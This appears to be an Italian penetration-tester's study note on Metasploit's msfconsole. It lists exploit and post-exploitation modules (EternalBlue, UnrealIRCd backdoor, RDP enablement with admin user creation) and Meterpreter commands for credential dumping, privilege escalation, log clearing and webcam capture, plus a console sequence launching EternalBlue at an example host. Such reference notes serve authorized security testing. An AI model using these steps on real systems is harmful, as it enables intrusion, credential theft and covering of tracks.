---
tags: [tool, cybersec, exploitation]
aliases: [Metasploit, Metasploit Framework]
ports_protocols: []
privileges: "user | root/sudo"
opsec_noise: "Rumoroso (esegue exploit e payload attivi)"
date: 2026-12-13
---

# 🛠️ msfconsole

## 📖 Descrizione e Funzionamento

**msfconsole** è l'interfaccia interattiva principale del **Metasploit Framework**, utilizzato per la verifica della reale sfruttabilità (*exploitation*) delle vulnerabilità individuate durante la fase di scansione. Come regola operativa di triage, se una vulnerabilità dispone di un modulo corrispondente in Metasploit, deve essere considerata ad **alta gravità**.

## 💻 Sintassi Base / Avvio

```bash
sudo service postgresql start
sudo msfdb init
msfconsole
```

## 🚩 Opzioni, Flag e Moduli Principali

- `exploit/windows/smb/ms17_010_eternalblue` → **EternalBlue (MS17-010):** Exploit remoto non autenticato su SMB (TCP 445) per esecuzione di codice arbitrario con privilegi elevati. Opzioni: `RHOSTS`, `RPORT` (445), `LHOST`, `VERIFY_ARCH`, `VERIFY_TARGET`.
- `auxiliary/scanner/ftp/anonymous` → **FTP Anonymous Scanner:** Verifica se un server FTP (TCP 21) consente l'accesso anonimo in lettura/scrittura.
- `mimikatz` (script Meterpreter) → **Estrazione credenziali in memoria:** Esegue `[[mimikatz]]` direttamente in memoria senza lasciare tracce su disco.
- `post/windows/manage/enable_rdp` → **Abilitazione RDP:** Abilita forzatamente RDP (TCP 3389), crea un utente nei gruppi `Local Administrators` e `Remote Desktop Users` e configura il port forwarding (`ENABLE`, `FORWARD`, `LPORT`, `USERNAME`, `PASSWORD`, `SESSION`).
- `exploit/unix/irc/unreal_ircd_3281_backdoor` → **UnrealIRCd Backdoor:** Exploit per ottenere shell `root` su IRC (porta 6667).
- **Architettura Moduli:** `Auxiliary` (scansione/fuzzing), `Encoders` (offuscamento/bad chars), `Exploits`, `Nops`, `Payloads` (es. Meterpreter Bind/Reverse TCP), `Post`.
- **Comandi Meterpreter principali** (payload in memoria tramite *Reflective DLL Injection*): `cat`/`cd`/`pwd`/`ls`, `lpwd`/`lcd`, `clearev` (pulisce Event Logs Windows), `download`, `upload`, `edit`, `execute`, `getuid`, `getsystem` (privilege escalation a `SYSTEM`), `sysinfo`, `screenshot`, `hashdump` (dump SAM), `idletime`, `ipconfig`, `migrate` (migra in processo stabile es. `explorer.exe`), `ps`, `resource`, `search`, `shell`, `webcam_list`, `webcam_snap`.

## 🚀 Utilizzi Pratici e Analisi Output

### 1. Validazione della sfruttabilità di una vulnerabilità

- **Obiettivo:** Verificare se una vulnerabilità rilevata da uno scanner automatico è realmente sfruttabile sul sistema target.
- **Comando:**
  ```bash
  N/D negli appunti
  ```
- **Output di esempio e lettura:**
  ```text
  N/D negli appunti
  ```
  > **Analisi:** N/D negli appunti

### 2. Sfruttamento EternalBlue (MS17-010) e scansione FTP anonimo

- **Obiettivo:** Eseguire l'exploit MS17-010 contro un host Windows vulnerabile o verificare l'accesso anonimo su FTP.
- **Comando:**
  ```text
  msf> use exploit/windows/smb/ms17_010_eternalblue
  msf exploit(windows/smb/ms17_010_eternalblue) > set RHOST 10.1.1.2
  msf exploit(windows/smb/ms17_010_eternalblue) > set LHOST 10.10.66.6
  msf exploit(windows/smb/ms17_010_eternalblue) > exploit

  msf> use auxiliary/scanner/ftp/anonymous
  msf auxiliary(scanner/ftp/anonymous) > set RHOSTS 172.16.20.136
  msf auxiliary(scanner/ftp/anonymous) > exploit
  ```
- **Output di esempio e lettura:**
  ```text
  [+] 172.16.20.136:21 - Anonymous READ (220 vsFTPd 3.0.3)
  ```
  > **Analisi:** Conferma l'accesso anonimo in lettura sul server FTP; per EternalBlue, `VERIFY_ARCH` e `VERIFY_TARGET` validano architettura e OS prima dell'invio dell'exploit.

## ⚠️ Note Operative, Limiti e Falsi Positivi

- **Privilegi e Requisiti:** Richiede autorizzazione esplicita nello *scope* prima di eseguire moduli di exploitation su sistemi di produzione.
- **Limiti e Falsi Positivi:** Il tester non deve limitarsi ai soli moduli predefiniti di Metasploit, ma saper sviluppare o adattare exploit personalizzati quando necessario.

## 🛡️ Rilevamento e Difesa (Blue Team)

- Monitorare con EDR/IDS i payload noti di Metasploit e applicare tempestivamente le patch per le vulnerabilità con exploit pubblici disponibili.

## 🔗 Argomenti Correlati

- **Teoria:** [[scansione-vulnerabilita-e-validazione]] · [[avvelenamento-llmnr-nbt-ns-e-smb]] · [[sicurezza-protocolli-rete-dns-snmp-smtp-ftp]] · [[post-sfruttamento-persistenza-e-pivoting]]
- **Tool correlati:** [[recon-ng]] · [[mimikatz]] · [[searchsploit]]
- **Playbook:** N/D
